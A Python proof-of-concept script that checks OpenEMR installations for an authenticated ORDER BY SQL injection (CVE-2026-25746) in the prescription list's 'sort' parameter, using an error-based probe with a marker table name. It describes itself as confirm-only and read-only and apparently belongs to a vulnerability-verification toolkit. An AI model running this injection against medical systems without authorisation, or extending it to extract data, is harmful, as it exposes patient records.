#!/usr/bin/env python3
"""
CVE-2026-25746 - OpenEMR < 8.0.0 Authenticated SQL Injection in prescription list
(read/confirm only)

C_Prescription::list_action -> Prescription::prescriptions_factory concatenates the GET
`sort` parameter into an ORDER BY clause without sanitization. An authenticated user with
the patients/rx ACL can inject SQL. Public PoC: ChrisSub08/CVE-2026-25746 (targets 7.0.4).

Request: GET /controller.php?prescription=&list=&id=1&sort=<injection>

Confirm (error-based, read-only): a benign sort=1 is valid SQL (no error); an injected
subquery referencing a non-existent table is echoed in a SQL error reflecting our marker.
No data modified.

Canonical AMENDER interface: --target --user --password --site --probe-file
Exit: 0 confirmed, 2 not confirmed, 3 env/connection error.
"""
import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    from _amender_lib import session_login
    import requests
except ImportError:
    sys.exit(3)

MARKER = "amndr_no_such_tbl_x7"


def q(sess, base, site, sort_val):
    try:
        r = sess.get(base + "/controller.php",
                     params={"prescription": "", "list": "", "id": "1",
                             "sort": sort_val, "site": site}, timeout=20, verify=False)
        return r.text
    except requests.RequestException:
        return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    args, _ = ap.parse_known_args()

    base = args.target.rstrip("/")
    sess = session_login(base, args.site, args.user, args.password)
    if sess is None:
        print("[-] Login failed - check credentials/site.")
        return 2

    benign = q(sess, base, args.site, "1")
    injected = q(sess, base, args.site, "(SELECT 1 FROM %s)" % MARKER)
    if benign is None or injected is None:
        print("[-] Request failed.")
        return 2

    inj_err = ("sql statement failed" in injected.lower() or "query failed" in injected.lower()) \
        and MARKER in injected
    ben_err = ("sql statement failed" in benign.lower() or "query failed" in benign.lower())

    if inj_err and not ben_err:
        print("[+] CVE-2026-25746 CONFIRMED - ORDER BY SQL injection in prescription sort param.")
        idx = injected.lower().find("sql statement failed")
        if idx < 0:
            idx = injected.lower().find("query failed")
        print(injected[idx:idx + 300])
        return 0
    print("[-] Not confirmed. injected_head=%r" % injected[:160])
    return 2


if __name__ == "__main__":
    sys.exit(main())
